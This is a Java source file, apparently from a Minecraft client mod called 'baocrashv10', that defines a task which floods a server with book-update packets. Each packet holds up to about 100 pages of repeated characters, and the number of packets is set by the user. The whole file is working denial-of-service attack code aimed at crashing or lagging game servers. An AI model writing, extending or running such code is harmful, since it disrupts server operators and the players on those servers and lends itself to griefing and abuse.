package com.baosmp.baocrashv10.tasks;

import com.baosmp.baocrashv10.helpers.PacketHelper;
import net.minecraft.client.MinecraftClient;
import net.minecraft.network.packet.c2s.play.BookUpdateC2SPacket;

import java.util.ArrayList;
import java.util.List;
import java.util.Optional;

public class TaskEdit1 implements NetTask {

    private static final MinecraftClient mc = MinecraftClient.getInstance();

    @Override public String name() { return "Edit1"; }
    @Override public String description() { return "Book update page burst"; }
    @Override public String[] argNames() { return new String[]{"packets", "pages", "size", "mode"}; }

    @Override
    public void run(String[] args) {
        int packets = args.length > 0 ? Integer.parseInt(args[0]) : 100;
        int pages   = args.length > 1 ? Integer.parseInt(args[1]) : 50;
        int size    = args.length > 2 ? Integer.parseInt(args[2]) : 200;
        String mode = args.length > 3 ? args[3].toUpperCase() : "LEGACY";

        String content;
        switch (mode) {
            case "INDEX" -> content = "{";
            case "NONE"  -> content = "x";
            default      -> content = ".";
        }
        final String body = content.repeat(Math.min(size, 200));

        PacketHelper.onClient(() -> {
            if (mc.player == null) return;
            int sel = mc.player.getInventory().getSelectedSlot();
            List<String> pageList = new ArrayList<>();
            for (int i = 0; i <= Math.min(pages, 100); i++) pageList.add(body);
            BookUpdateC2SPacket pkt = new BookUpdateC2SPacket(sel, pageList, Optional.of("bao"));
            for (int i = 0; i < packets; i++) PacketHelper.send(pkt);
        });
    }
}